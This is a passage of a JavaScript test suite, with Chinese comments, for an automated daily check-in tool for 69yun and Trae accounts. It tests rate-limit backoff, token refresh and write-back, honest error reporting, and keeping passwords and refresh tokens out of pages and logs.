    assert.ok(m <= 60, `退避阶梯不该出现小时级值（${m} 分钟 = ${m / 60} 小时）`);
  }
  // 阶梯必须与「真的产出 rate_limited」配套，否则它一次都不会被读到。
  // 触发它的是 **429**（唯一的限频信号）；5xx 走 waiting，不读阶梯（那条在下面另测）。
  const kv = fakeKv();
  seed69yun(kv, "user@69yun.com", { cookie: "old=expired" });
  const stub = stubUpstream({
    "POST /user/checkin": { status: 302, body: "" },
    "POST /auth/login": { status: 429, body: "too many requests" },
  });
  try {
    const now = cst(10);
    kv.advanceTo(now * 1000);
    const { summary } = await yun69Tick(kv, now);
    const acct = planOf(summary, "69yun").accounts[0];
    assert.equal(acct.status, "rate_limited", "429 必须产出 rate_limited（阶梯的唯一触发点）");
    // 读回调度索引：退避时间必须按分钟落进去（首次 = 5 分钟 = 300 秒）
    const index = JSON.parse(kv.store.get("v1:schedidx:69yun"));
    const entry = index.entries["user69yun.com"] || index.entries["user@69yun.com"];
    const gap = entry.retryAt - now;
    assert.ok(gap > 0, "rate_limited 后必须排 retryAt，否则会每 30 分钟重试一次");
    assert.ok(gap <= 31 * 60, `退避应落在分钟量级，实际 ${gap} 秒（${(gap / 3600).toFixed(1)} 小时）`);
  } finally { stub.restore(); }
});

test("[69yun] 签到必须 redirect:manual：自动跟随会把登录页 200 当成签到响应", async () => {
  const kv = fakeKv();
  seed69yun(kv);
  const stub = stubUpstream({
    "POST /user/checkin": { payload: { ret: 1, msg: "ok" } },
  });
  try {
    await yun69Tick(kv);
    const checkinCall = stub.seen.find((r) => r.path === "/user/checkin");
    // stub 里拿不到 redirect 参数（fetch init 里的），但可以验证请求头里有 Referer
    assert.equal(checkinCall.headers.Referer, "https://69yun69.com/user");
    assert.equal(checkinCall.headers.Origin, "https://69yun69.com");
  } finally { stub.restore(); }
});

// 既然实测证明没有传播延迟，那么「重新登录后首击仍 3xx」就是真的异常，
// 不该粉饰成 waiting —— waiting 会静静混过去，用户看不出这轮不对劲。
test("[69yun] 重新登录后首击仍 3xx 报 error，不粉饰成 waiting", async () => {
  const kv = fakeKv();
  seed69yun(kv, "user@69yun.com", { cookie: "old=expired" });
  const stub = stubUpstream({
    "POST /user/checkin": { status: 302, body: "" },   // 两次都 3xx
    "POST /auth/login": { payload: { ret: 1 }, headers: { "set-cookie": ["uid=1", "key=k3"] } },
  });
  try {
    const { summary } = await yun69Tick(kv);
    const acct = planOf(summary, "69yun").accounts[0];
    assert.equal(acct.status, "error", `首击 3xx 是真异常，应报 error：实际 ${acct.status}`);
    assert.notEqual(acct.status, "waiting", "没有传播延迟，waiting 是不诚实的归因");
    assert.match(acct.message, /重定向/);
  } finally { stub.restore(); }
});

test("[69yun] uid 从邮箱派生，trim 后取值", () => {
  const tool = findTool("69yun");
  assert.equal(tool.uidOf({ values: { email: "user@69yun.com" } }), "user@69yun.com");
  assert.equal(tool.uidOf({ values: { email: "  user@69yun.com  " } }), "user@69yun.com");
});

test("[69yun] 单步 cost=4 覆盖最坏情况（2026-10-04 8→7→4，删掉两步空转）", () => {
  const tool = findTool("69yun");
  assert.deepEqual(tool.hosts, ["69yun69.com"]);
  assert.equal(tool.steps.length, 1);
  // 最坏 3 笔（1 签到 3xx + 1 登录 + 1 再签到）+ 1 余量 = 4
  assert.equal(tool.steps[0].cost, 4);
  // cost 是开跑前的静态准入判据（budget.fits），往小了改才危险：装不下会发一张假票
  assert.ok(tool.steps[0].cost >= 3, "cost 低于真实上界 3，fits() 会放行装不下的步骤");
  assert.equal(tool.schedule.resetHour, 0);
  assert.equal(tool.schedule.notBeforeHour, 0);
});

test("[69yun] 非 200 非 3xx 的签到响应报 error 而不是冒充成功", async () => {
  const kv = fakeKv();
  seed69yun(kv);
  const stub = stubUpstream({
    "POST /user/checkin": { status: 500, body: "internal error" },
  });
  try {
    const { summary } = await yun69Tick(kv);
    const acct = planOf(summary, "69yun").accounts[0];
    assert.notEqual(acct.status, "claimed");
    assert.notEqual(acct.status, "already");
    assert.match(acct.message, /HTTP 500/);
  } finally { stub.restore(); }
});

test("[69yun] 密码字段渲染成 password 控件，不以明文回显", async () => {
  const kv = fakeKv();
  const { uid } = seed69yun(kv);
  const env = envFor(kv);
  for (const path of ["/account/new?tool=69yun", `/account/69yun/${encodeURIComponent(uid)}/edit`]) {
    const html = (await authed(path, env)).text;
    // 控件类型：password 才遮住。text 会把用户输入的密码明文摆在屏幕上，
    // 旁边有人或截图都会泄露，而这家凭据就是真密码（另三家的 token 遮不遮无所谓）
    assert.match(html, /id="f-password"[^>]*type="password"/,
      `${path} 的密码字段不是 password 控件，密码明文显示`);
    // 自动填充策略：编辑态存的是这个账号的密码，让浏览器 autofill 当前的登录密码
    // 等于把密码主动递给了下一个访问该站点的脚本
    assert.match(html, /id="f-password"[^>]*autocomplete="new-password"/,
      `${path} 的密码字段会让浏览器自动填充当前密码`);
  }
  // 更关键的一层：password 控件也不能把已存的值塞进 value —— 那等于换个控件继续泄露
  const edit = (await authed(`/account/69yun/${encodeURIComponent(uid)}/edit`, env)).text;
  assert.doesNotMatch(edit, /id="f-password"[^>]*value="[^"]+"/,
    "编辑页把已存密码写进了 value 属性");
});

// ═══════════ Trae ═══════════
//
// Trae 的方言比 Qoder 更刁：一套域名、两组鉴权头、业务码藏在中文 message 里、
// 空 body 的 200 既可能是"已签到"也可能是"响应结构异常"。
// 三条踩过的坑逐条钉成断言。

// 所有端点同一个域名。分组的是鉴权头，不是域名 —— 两个同值常量会让
// "白名单只放行了某一组"这种错觉顺着代码蔓延，断言也会退化成恒真。
const TRAE_HOST = "api.trae.cn";

function seedTrae(kv, uid = "991001", { exp = cst(60), device = "1234567890123456", expiresAt } = {}) {
  kv.store.set("v1:tool:trae", JSON.stringify({}));
  kv.store.set(`v1:acct:trae:${uid}`, JSON.stringify({
    label: `T 主号-${uid}`,
    cred: {
      accessToken: mkJwt({ sub: "ignored-by-trae", exp }),
      refreshToken: "rt-trae-old-AAAAAAAA",
      ahaDeviceId: device,
      ...(expiresAt === undefined ? { expiresAt: String(cst(40)) } : { expiresAt: String(expiresAt) }),
    },
    createdAt: 1, updatedAt: 1,
  }));
  kv.store.set("v1:schedidx:trae", JSON.stringify({ day: null, entries: {} }));
  return uid;
}

const traeTick = (kv, now = cst(10)) => tickWith(kv, [findTool("trae")], 45, now);
const statusOf = (checked, credits) => ({ payload: { checked_in: checked, credits, enable: true } });

test("[trae] 两个域名的鉴权头不共用：换票/用户信息用 x-cloudide-token，签到用 Cloud-IDE-JWT + x-device-id", async () => {
  const kv = fakeKv();
  const uid = seedTrae(kv);
  const stub = stubUpstream({
    "POST /trae/api/v2/ug/checkin_credits/status": statusOf(false, 0),
    "POST /trae/api/v2/ug/checkin_credits/claim": { payload: { code: 0, message: "success", credits: 100 } },
    "POST /trae/api/v2/pay/ide_user_ent_usage": { payload: { user_entitlement_pack_list: [{ entitlement_base_info: { quota: { credits_limit: 500 } }, usage: { credits_amount: 120 } }] } },
  });
  try {
    await traeTick(kv);
    const status = stub.seen.find((r) => r.path.endsWith("/status"));
    const info = stub.seen.find((r) => r.path.endsWith("GetUserInfo"));
    assert.equal(status.host, TRAE_HOST);
    assert.match(status.headers.Authorization, /^Cloud-IDE-JWT eyJ/);
    assert.equal(status.headers["x-device-id"], "1234567890123456");
    assert.equal(status.headers["x-cloudide-token"], undefined, "签到侧不该带用户信息的鉴权头");
    assert.equal(stub.seen.filter((r) => r.path.endsWith("/claim")).length, 1);
    assert.equal(uid, "991001");
  } finally { stub.restore(); }
});

test("[trae] HTTP 200 + 空 body 不能被判成签到成功", async () => {
  const kv = fakeKv();
  seedTrae(kv);
  const stub = stubUpstream({
    "POST /trae/api/v2/ug/checkin_credits/status": { payload: {} },
    // 空 body：code 缺失，不能拿 `code || 0` 兜成 code=0（成功），
    // 否则当天上闩、退避暂停还被顺手清空
    "POST /trae/api/v2/ug/checkin_credits/claim": { body: "", status: 200 },
    "POST /trae/api/v2/pay/ide_user_ent_usage": { payload: { user_entitlement_pack_list: [] } },
  });
  try {
    const { summary } = await traeTick(kv);
    const view = planOf(summary, "trae").accounts[0];
    assert.equal(view.status, "error", "空响应被当成成功");
    assert.match(view.message, /结构异常/);
  } finally { stub.restore(); }
});

test("[trae] 「请求已过期」「账号已在其他设备登录」不许被当成今日已签", async () => {
  // 不能用裸 msg.includes("已") 判"已签到"：这两种完全不同的故障都会被报成成功
  for (const msg of ["请求已过期", "账号已在其他设备登录"]) {
    const kv = fakeKv();
    seedTrae(kv);
    const stub = stubUpstream({
      "POST /trae/api/v2/ug/checkin_credits/status": statusOf(false, 77),
      "POST /trae/api/v2/ug/checkin_credits/claim": { payload: { code: 40012, message: msg } },
      "POST /trae/api/v2/pay/ide_user_ent_usage": { payload: { user_entitlement_pack_list: [] } },
    });
    try {
      const { summary } = await traeTick(kv);
      const view = planOf(summary, "trae").accounts[0];
      assert.notEqual(view.status, "already", `「${msg}」被收窄前的正则误判成已签到`);
      assert.notEqual(view.status, "claimed");
      assert.equal(view.status, "error");
      // 失败必须借自己的话报失败（审核 B1 的回归锁）：旧实现会继续读额度包，
      // 把 status.credits（77）当成"本次领到"写进文案与积分列 —— 一笔从未发生的账。
      assert.match(view.message, new RegExp(msg), `失败原因被吞掉了：${view.message}`);
      assert.ok(!/签到 \+/.test(view.message), `失败的领取不许报「签到 +N」：${view.message}`);
      assert.equal(view.credits, 0, `失败的领取不许计积分：${view.credits}`);
      assert.equal(stub.seen.filter((r) => r.path.endsWith("/ide_user_ent_usage")).length, 0,
        "领取失败后不该再白读一次额度包");
    } finally { stub.restore(); }
  }
});

test("[trae] 「今天已签到」这类说法要判成 already", async () => {
  const kv = fakeKv();
  seedTrae(kv);
  const stub = stubUpstream({
    // status 说"没签"、claim 说"已签"（上游自相矛盾）：此时 status.credits 也不许记账
    "POST /trae/api/v2/ug/checkin_credits/status": statusOf(false, 77),
    "POST /trae/api/v2/ug/checkin_credits/claim": { payload: { code: 40001, message: "今天已签到，请明天再来" } },
    "POST /trae/api/v2/pay/ide_user_ent_usage": { payload: { user_entitlement_pack_list: [] } },
  });
  try {
    const { summary } = await traeTick(kv);
    const view = planOf(summary, "trae").accounts[0];
    assert.equal(view.status, "already");
    // 「上游说已领」同样不是"本次领到"：不许报「签到 +N」，更不许把 status.credits 记成积分。
    // （旧断言只查了并不存在的 `本次 +0` 文案 —— 拦不住真出现的那句「签到 +77」。）
    assert.match(view.message, /今天已签到/, `该用上游给的说法：${view.message}`);
    assert.ok(!/签到 \+/.test(view.message), `already 不该报「签到 +N」：${view.message}`);
    assert.equal(view.credits, 0, `already 不该计积分：${view.credits}`);
  } finally { stub.restore(); }
});

test("[trae] 9095 是「今日已签」的显式码，不依赖文案正则", async () => {
  // 旧实现只靠收窄正则判"已签"：上游哪天把 9095 的文案改成别的说法（甚至空串），
  // "今天已经签过"就会掉进 error，被报成故障并白白重试
  const kv = fakeKv();
  seedTrae(kv);
  const stub = stubUpstream({
    "POST /trae/api/v2/ug/checkin_credits/status": statusOf(false, 55),
    "POST /trae/api/v2/ug/checkin_credits/claim": { payload: { code: 9095, message: "" } },
    "POST /trae/api/v2/pay/ide_user_ent_usage": { payload: { user_entitlement_pack_list: [] } },
  });
  try {
    const { summary } = await traeTick(kv);
    const view = planOf(summary, "trae").accounts[0];
    assert.equal(view.status, "already");
    assert.equal(view.credits, 0, "already 不该计积分");
    assert.ok(!/签到 \+/.test(view.message), `already 不该报「签到 +N」：${view.message}`);
    assert.equal(stub.seen.filter((r) => r.path.endsWith("/claim")).length, 1);
  } finally { stub.restore(); }
});

test("[trae] 状态回业务码 1001（HTTP 200）也认成鉴权失败：强制换票后重读，不拿死票去 claim", async () => {
  const kv = fakeKv();
  // 票还很新（远超 72h 提前续期线）：第一跳 ensureToken 不动它，全靠 1001 触发强制换
  seedTrae(kv, "991013", { expiresAt: cst(300000) });
  let statusCalls = 0;
  const stub = stubUpstream({
    "POST /trae/api/v2/ug/checkin_credits/status": () => {
      statusCalls += 1;
      return statusCalls === 1 ? { payload: { code: 1001, message: "未认证" } } : statusOf(true, 100);
    },
    "POST /cloudide/api/v3/trae/oauth/ExchangeToken": {
      payload: { Result: { Token: mkJwt({ sub: "x", exp: cst(120) }), RefreshToken: "rt-after-1001", TokenExpireAt: cst(120) } },
    },
  });
  try {
    const { summary } = await traeTick(kv);
    const view = planOf(summary, "trae").accounts[0];
    assert.equal(view.status, "already", `1001 该触发换票重读：${view.message}`);
    assert.equal(stub.seen.filter((r) => r.path.endsWith("/claim")).length, 0,
      "状态已被判鉴权失败，不许拿死票去发 claim");
    assert.equal(stub.seen.filter((r) => r.path.endsWith("ExchangeToken")).length, 1);
    assert.equal(JSON.parse(kv.store.get("v1:acct:trae:991013")).cred.refreshToken, "rt-after-1001",
      "换出的新串必须当场落盘");
    // 重读必须用新票
    const reads = stub.seen.filter((r) => r.path.endsWith("/status"));
    assert.notEqual(reads[0].headers.Authorization, reads[1].headers.Authorization);
  } finally { stub.restore(); }
});

test("[trae] 领取回业务码 1001：强制换票并立即重领一次，第二次成功照常记账", async () => {
  const kv = fakeKv();
  seedTrae(kv, "991014", { expiresAt: cst(300000) });
  let claimCalls = 0;
  const stub = stubUpstream({
    "POST /trae/api/v2/ug/checkin_credits/status": statusOf(false, 88),
    "POST /trae/api/v2/ug/checkin_credits/claim": () => {
      claimCalls += 1;
      return claimCalls === 1
        ? { payload: { code: 1001, message: "未认证" } }
        : { payload: { code: 0, message: "success", credits: 88 } };
    },
    "POST /cloudide/api/v3/trae/oauth/ExchangeToken": {
      payload: { Result: { Token: mkJwt({ sub: "x", exp: cst(120) }), RefreshToken: "rt-claim-rotated", TokenExpireAt: cst(120) } },
    },
    "POST /trae/api/v2/pay/ide_user_ent_usage": { payload: { usage_summary: { total_amount: 500, consumed_amount: 100 } } },
  });
  try {
    const { summary } = await traeTick(kv);
    const view = planOf(summary, "trae").accounts[0];
    assert.equal(view.status, "claimed");
    assert.equal(view.credits, 88);
    assert.match(view.message, /额度包剩余 400/);
    assert.equal(claimCalls, 2, "1001 后应当场重领一次");
    assert.equal(stub.seen.filter((r) => r.path.endsWith("ExchangeToken")).length, 1);
    assert.equal(JSON.parse(kv.store.get("v1:acct:trae:991014")).cred.refreshToken, "rt-claim-rotated");
    // 第二次领取用的必须是换出的新票
    const claims = stub.seen.filter((r) => r.path.endsWith("/claim"));
    assert.notEqual(claims[0].headers.Authorization, claims[1].headers.Authorization);
  } finally { stub.restore(); }
});

test("[trae] 9074 走退避阶梯，且退避期内不排队", async () => {
  const kv = fakeKv();
  seedTrae(kv);
  const busy = {
    "POST /trae/api/v2/ug/checkin_credits/status": statusOf(false, 0),
    "POST /trae/api/v2/ug/checkin_credits/claim": { payload: { code: 9074, message: "当前参与用户太多" } },
    "POST /trae/api/v2/pay/ide_user_ent_usage": { payload: { user_entitlement_pack_list: [] } },
  };
  const stub = stubUpstream(busy);
  try {
    const now = cst(10);
    const first = planOf((await traeTick(kv, now)).summary, "trae").accounts[0];
    assert.equal(first.status, "rate_limited");
    const entry = schedEntryOf(kv, "trae", "991001");
    assert.equal(entry.rateStrikes, 1);
    assert.equal(entry.retryAt, now + 30 * 60, "第一档 30 分钟");
    assert.equal((await traeTick(kv, now + 10 * 60)).summary.ran, 0, "退避期内不该排队");
    await traeTick(kv, now + 31 * 60);
    assert.equal(schedEntryOf(kv, "trae", "991001").rateStrikes, 2, "第二档该更长了");
    assert.equal(schedEntryOf(kv, "trae", "991001").retryAt - (now + 31 * 60), 60 * 60);
  } finally { stub.restore(); }
});

test("[trae] enable=false 是「活动未开」，不是今日已领也不是失败", async () => {
  const kv = fakeKv();
  seedTrae(kv);
  const stub = stubUpstream({ "POST /trae/api/v2/ug/checkin_credits/status": { payload: { checked_in: false, enable: false } } });
  try {
    const { summary } = await traeTick(kv);
    assert.equal(planOf(summary, "trae").accounts[0].status, "inactive");
    assert.equal(stub.seen.filter((r) => r.path.endsWith("/claim")).length, 0);
  } finally { stub.restore(); }
});

test("[trae] checked_in=true 直接收手，一次 claim 都不发", async () => {
  const kv = fakeKv();
  seedTrae(kv);
  const stub = stubUpstream({
    "POST /trae/api/v2/ug/checkin_credits/status": statusOf(true, 380),
    "POST /trae/api/v2/ug/checkin_credits/claim": { payload: { code: 0, message: "不该被调用" } },
  });
  try {
    const { summary } = await traeTick(kv);
    const view = planOf(summary, "trae").accounts[0];
    assert.equal(view.status, "already");
    assert.match(view.message, /380/);
    assert.equal(stub.seen.filter((r) => r.path.endsWith("/claim")).length, 0);
  } finally { stub.restore(); }
});

test("[trae] 额度包优先用 usage_summary（pack 的 quota 不带 credits_limit 时不算出 0）", async () => {
  const kv = fakeKv();
  seedTrae(kv);
  const stub = stubUpstream({
    "POST /trae/api/v2/ug/checkin_credits/status": { payload: { checked_in: false, credits: 0, enable: true } },
    "POST /trae/api/v2/ug/checkin_credits/claim": { payload: { code: 0, message: "success", credits: 100 } },
    "POST /trae/api/v2/pay/ide_user_ent_usage": { payload: {
      usage_summary: { total_amount: 5200, consumed_amount: 63.15 },
      user_entitlement_pack_list: [{ entitlement_base_info: { quota: { enable_solo_agent: true } }, usage: {} }],
    } },
  });
  try {
    const { summary } = await traeTick(kv);
    const view = planOf(summary, "trae").accounts[0];
    assert.match(view.message, /剩余 5136\.85/, "usage_summary 优先：5200 - 63.15 = 5136.85");
    // 三个签到/额度接口的请求体都必须带 req_source=1（按真实抓包），
    // 少了或改错了上游可能返回空结构。
    for (const path of ["/checkin_credits/status", "/checkin_credits/claim", "/ide_user_ent_usage"]) {
      const req = stub.seen.find((r) => r.path.endsWith(path));
      assert.ok(req, `没找到请求：${path}`);
      const body = JSON.parse(req.body);
      assert.equal(body.req_source, 1, `${path} 的 req_source 应为 1，实际 ${body.req_source}`);
    }
  } finally { stub.restore(); }
});

test("[trae] 签到积分取 status 的 credits，账号级积分随之记上", async () => {
  // status 的 credits 是**本次签到奖励的积分**（不是累计余额）：claim 接口不返回它，
  // 所以签到前读一次 status 是唯一的来源。这条断言盯住两个出口 ——
  // 文案里的「签到 +N」与回传给内核的 credits —— 两者都靠它，缺一个都会静默显示 0。
  const kv = fakeKv();
  seedTrae(kv);
  const stub = stubUpstream({
    "POST /trae/api/v2/ug/checkin_credits/status": statusOf(false, 50),
    "POST /trae/api/v2/ug/checkin_credits/claim": { payload: { code: 0, message: "success" } },
    "POST /trae/api/v2/pay/ide_user_ent_usage": { payload: { usage_summary: { total_amount: 500, consumed_amount: 20 } } },
  });
  try {
    const { summary } = await traeTick(kv);
    const view = planOf(summary, "trae").accounts[0];
    assert.equal(view.status, "claimed");
    assert.match(view.message, /签到 \+50/, `文案要报出本次签到积分：${view.message}`);
    assert.match(view.message, /额度包剩余 480/, "余额也要报");
    // 账号级积分是列表页与成就统计的数据源；读错字段会让这里恒为 0
    const log = JSON.parse(kv.store.get([...kv.store.keys()].find((k) => k.startsWith("v1:run:trae:"))));
    assert.equal(log.credits, 50, `运行日志里的积分该是 50，实际 ${log.credits}`);
  } finally { stub.restore(); }
});

test("[trae] status 没给 credits 时报 0，不拿余额冒充本次奖励", async () => {
  // 上游没给就是没给 —— 报 0 是诚实的「没有数值」，而拿 usage 的余额来填
  // 会让「本次签到得多少」变成一个跟签到无关的数。
  const kv = fakeKv();
  seedTrae(kv);
  const stub = stubUpstream({
    "POST /trae/api/v2/ug/checkin_credits/status": { payload: { checked_in: false, enable: true } },
    "POST /trae/api/v2/ug/checkin_credits/claim": { payload: { code: 0, message: "success" } },
    "POST /trae/api/v2/pay/ide_user_ent_usage": { payload: { usage_summary: { total_amount: 500, consumed_amount: 20 } } },
  });
  try {
    const { summary } = await traeTick(kv);
    const view = planOf(summary, "trae").accounts[0];
    assert.equal(view.status, "claimed", "积分读不到不影响签到本身成功");
    assert.match(view.message, /签到 \+0/, `没给就该报 0：${view.message}`);
    // 余额照报（那是另一个真实数字），但绝不能被填进"本次签到得多少"那个位置
    assert.match(view.message, /额度包剩余 480/, "余额是独立信息，不该因为取不到本次积分而消失");
    const log = JSON.parse(kv.store.get([...kv.store.keys()].find((k) => k.startsWith("v1:run:trae:"))));
    assert.equal(log.credits, 0, "账号级积分不能拿额度包余额充数");
  } finally { stub.restore(); }
});

test("[trae] 临近到期才换票；换出的新串当场写回，旧串不进日志", async () => {
  const kv = fakeKv();
  seedTrae(kv, "991002", { expiresAt: cst(10) + 3600 });   // 只剩 1 小时，落在 72 小时提前量里
  const stub = stubUpstream({
    "POST /cloudide/api/v3/trae/oauth/ExchangeToken": { payload: { Result: { Token: mkJwt({ sub: "x", exp: cst(120) }), RefreshToken: "rt-trae-ROTATED-zzz", TokenExpireAt: cst(120) * 1000 } } },
    "POST /trae/api/v2/ug/checkin_credits/status": statusOf(false, 0),
    "POST /trae/api/v2/ug/checkin_credits/claim": { payload: { code: 0, message: "success", credits: 50 } },
    "POST /trae/api/v2/pay/ide_user_ent_usage": { payload: { user_entitlement_pack_list: [] } },
  });
  try {
    await traeTick(kv);
    const cred = JSON.parse(kv.store.get("v1:acct:trae:991002")).cred;
    assert.equal(cred.refreshToken, "rt-trae-ROTATED-zzz");
    // TokenExpireAt 给的是毫秒，必须折算成秒存
    assert.equal(Number(cred.expiresAt), cst(120), "毫秒没折算，续期判断会永远认为已过期");
    const blob = logKeys(kv).map((k) => `${k}${kv.store.get(k)}${JSON.stringify(kv.metas.get(k) || {})}`).join("");
    assert.ok(!blob.includes("rt-trae-ROTATED-zzz") && !blob.includes("rt-trae-old"), "refresh_token 进了日志");
  } finally { stub.restore(); }
});

test("[trae] 票据还很新时不该白换票", async () => {
  const kv = fakeKv();
  seedTrae(kv, "991003", { expiresAt: cst(200) });      // 还剩 190 小时
  const stub = stubUpstream({
    "POST /trae/api/v2/ug/checkin_credits/status": statusOf(false, 0),
    "POST /trae/api/v2/ug/checkin_credits/claim": { payload: { code: 0, message: "success", credits: 10 } },
    "POST /trae/api/v2/pay/ide_user_ent_usage": { payload: { user_entitlement_pack_list: [] } },
  });
  try {
    await traeTick(kv);
    assert.equal(stub.seen.filter((r) => r.path.endsWith("ExchangeToken")).length, 0, "每天白换一次票既烧配额又像限频");
  } finally { stub.restore(); }
});

test("[trae] 换票被拒时把错误码翻成人话：10101/20101/20403/20405 各有处置", async () => {
  // 真实形态：HTTP 400 + ResponseMetadata.Error.Code，原话在 Data["__Message.error"]。
  // 只报「HTTP 400」时用户看到的是"网络问题"，实际是这个号该重新录凭据了 ——
  // 丢掉码之后「该重录」和「上游抖动」在 /runs 里长得一模一样。
  const cases = [
    ["10101", "refresh token is not matched to the client", /客户端不匹配/],
    ["20101", "refresh token is invalid", /失效|轮换/],
    ["20403", "token device not match", /设备不匹配/],
    ["20405", "device proof required", /设备证明/],
  ];
  for (const [code, raw, expect] of cases) {
    const kv = fakeKv();
    seedTrae(kv, "991010", { expiresAt: cst(9) });   // 已过期：续期失败必须走硬失败文案
    const stub = stubUpstream({
      "POST /cloudide/api/v3/trae/oauth/ExchangeToken": {
        status: 400,
        payload: { ResponseMetadata: { Error: { Code: code, Data: { "__Message.error": raw }, Message: "无效参数：{__Message.field}." } } },
      },
    });
    try {
      const { summary } = await traeTick(kv);
      const view = planOf(summary, "trae").accounts[0];
      assert.equal(view.status, "login_required", `${code}：续期被拒该报 login_required`);
      assert.match(view.message, /登录态已过期/, `${code}：丢了「登录态已过期」这个上下文：${view.message}`);
      assert.match(view.message, new RegExp(`code ${code}`), `${code}：码要露出来（用户靠它搜、判断该等还是该重录）：${view.message}`);
      assert.ok(view.message.includes(raw), `${code}：上游原话被吞了：${view.message}`);
      assert.match(view.message, expect, `${code}：没翻成人话：${view.message}`);
      assert.doesNotMatch(view.message, /HTTP 400），需要重新取一次凭据/, `${code}：退回了笼统文案`);
    } finally { stub.restore(); }
  }
});

test("[trae] 换票被拒但响应体解析不出任何码时，兜底文案仍要说清是 4xx 被拒", async () => {
  // 网关裸 400（非 JSON）是最坏形态：没有码可翻，但也不能只说「换票失败」——
  // 4xx 意味着这次尝试被明确拒绝，用户的第一处置是重录取凭据。
  const kv = fakeKv();
  seedTrae(kv, "991011", { expiresAt: cst(9) });
  const stub = stubUpstream({ "POST /cloudide/api/v3/trae/oauth/ExchangeToken": { status: 400, body: "gateway boom" } });
  try {
    const { summary } = await traeTick(kv);
    const view = planOf(summary, "trae").accounts[0];
    assert.equal(view.status, "login_required");
    assert.match(view.message, /HTTP 400/, `兜底也得报出状态码：${view.message}`);
    assert.doesNotMatch(view.message, /code \d+/, "没解析出码就不许编一个");
  } finally { stub.restore(); }
});

test("[trae] 401 后强制续期也失败时，报出真因而不是一句「救不回来」", async () => {
  // 这条路径曾把 again.error 整个丢掉：消息和任何一次普通失效一模一样，
  // 用户看不出是票与换票端不同源（10101，要重录）还是上游 5xx（等恢复就够）
  const kv = fakeKv();
  seedTrae(kv, "991012", { expiresAt: cst(200) });   // 票还很新：第一次 ensureToken 不换票，401 后才强制换
  const stub = stubUpstream({
    "POST /trae/api/v2/ug/checkin_credits/status": { status: 401, body: "unauthorized" },
    "POST /cloudide/api/v3/trae/oauth/ExchangeToken": {
      status: 400,
      payload: { ResponseMetadata: { Error: { Code: "10101", Data: { "__Message.error": "refresh token is not matched to the client" } } } },
    },
  });
  try {
    const { summary } = await traeTick(kv);
    const view = planOf(summary, "trae").accounts[0];
    assert.equal(view.status, "login_required");
    assert.match(view.message, /10101/, `强制续期的真因被「救不回来」吞了：${view.message}`);
    assert.match(view.message, /客户端不匹配/, `没翻成人话：${view.message}`);
  } finally { stub.restore(); }
});

test("[trae] 点「测试」把票续了也要写回，否则一点测试就烧掉账号", async () => {
  const kv = fakeKv();
  seedTrae(kv, "991004", { expiresAt: cst(10) + 600 });
  const stub = stubUpstream({
    "POST /cloudide/api/v3/trae/oauth/ExchangeToken": { payload: { Result: { Token: mkJwt({ sub: "x", exp: cst(120) }), RefreshToken: "rt-from-validate", TokenExpireAt: cst(120) } } },
    "POST /trae/api/v2/ug/checkin_credits/status": statusOf(true, 100),
  });
  try {
    const res = await hit("/account/trae/991004/validate", { method: "POST", body: form({ pwd: PASSWORD }), env: envFor(kv) });
    assert.equal(res.status, 200);
    // 断言必须正面命中「登录态有效」本身：兜底把新串写回后页面照样出现
    // 「已换新凭据」，只看那句副产物的话，崩溃本身会被当成成功。
    assert.match(res.text, /登录态有效/, `validate 没跑通：${res.text.slice(0, 300)}`);
    assert.doesNotMatch(res.text, /is not defined|ReferenceError/, "界面不该把崩溃当成结果");
    assert.equal(JSON.parse(kv.store.get("v1:acct:trae:991004")).cred.refreshToken, "rt-from-validate",
      "validate 期间换出的新串没落盘：旧串已被上游消耗，账号当场变砖");
    assert.match(res.text, /新凭据已写回/, "页面要说清楚这次动了凭据");
    assert.ok(!res.text.includes("rt-from-validate"), "新串不许出现在页面上");
  } finally { stub.restore(); }
});

test("[trae] uid 来自 GetUserInfo；取不到就拒存并说清原因", async () => {
  const kv = fakeKv();
  kv.store.set("v1:tool:trae", JSON.stringify({}));
  const token = mkJwt({ sub: "not-the-uid", exp: cst(60) });
  const stub = stubUpstream({ "POST /cloudide/api/v3/trae/GetUserInfo": { payload: { Result: { UserID: 778899001, ScreenName: "小明" } } } });
  try {
    const ok = await hit("/account/trae/new", {
      method: "POST", env: envFor(kv),
      body: form({ pwd: PASSWORD, label: "trae 号", accessToken: token, refreshToken: "rt-1", ahaDeviceId: "1234567890123456" }),
    });
    assert.equal(ok.status, 303);
    assert.ok(kv.store.has("v1:acct:trae:778899001"), "uid 该是上游认的 UserID");
  } finally { stub.restore(); }

  const bad = stubUpstream({ "POST /cloudide/api/v3/trae/GetUserInfo": { status: 401, body: "expired" } });
  try {
    const res = await hit("/account/trae/new", {
      method: "POST", env: envFor(kv),
      body: form({ pwd: PASSWORD, label: "坏票", accessToken: token, refreshToken: "rt-2", ahaDeviceId: "1234567890123456" }),
    });
    assert.equal(res.status, 400);
    assert.match(res.text, /UserID|失效/);
    assert.ok(!kv.store.has("v1:acct:trae:undefined"), "取不到 uid 却存了个畸形键");
  } finally { bad.restore(); }
});

test("[trae] Aha 设备号在录入时就要求 8–20 位数字", async () => {
  // 设备号校验必须发生在录入时：7 位值若静默放过去，会每天撞 9074 ——
  // 一个立刻能说明白的错被变成每周都难查一次的怪病。
  // 上限 2026-10-16 从 16 放宽到 20：参考项目在真实客户端上见过的注册号是 12–20 位，
  // 16 只是当时的观察值；但也不能收紧下界 —— 手上现成的 8–15 位账号会被挡在录入之外，
  // 症状只是表单红字，与上游毫无关系，容易被误判成"平台坏了"。
  const kv = fakeKv();
  kv.store.set("v1:tool:trae", JSON.stringify({}));
  let seq = 55;
  const stub = stubUpstream({ "POST /cloudide/api/v3/trae/GetUserInfo": () => ({ payload: { Result: { UserID: (seq += 1) } } }) });
  try {
    for (const bad of ["1234567", "123456789012345678901", "abcdef1234567890", "12345678a"]) {
      const res = await hit("/account/trae/new", {
        method: "POST", env: envFor(kv),
        body: form({ pwd: PASSWORD, label: "设备号不对", accessToken: mkJwt({ exp: cst(60) }), refreshToken: "rt", ahaDeviceId: bad }),
      });
      assert.equal(res.status, 400, `${bad} 居然过了校验`);
      assert.match(res.text, /8–20 位/);
    }
    // 边界两侧都必须真的能录进去，否则"放宽"只是把校验删了
    for (const good of ["12345678", "1234567890123456", "12345678901234567890"]) {
      const uid = seq + 1;
      const res = await hit("/account/trae/new", {
        method: "POST", env: envFor(kv),
        body: form({ pwd: PASSWORD, label: `设备号${good.length}位`, accessToken: mkJwt({ exp: cst(60) }), refreshToken: "rt", ahaDeviceId: good }),
      });
      assert.equal(res.status, 303, `${good}（${good.length} 位）被误拒了：${res.text.slice(0, 200)}`);
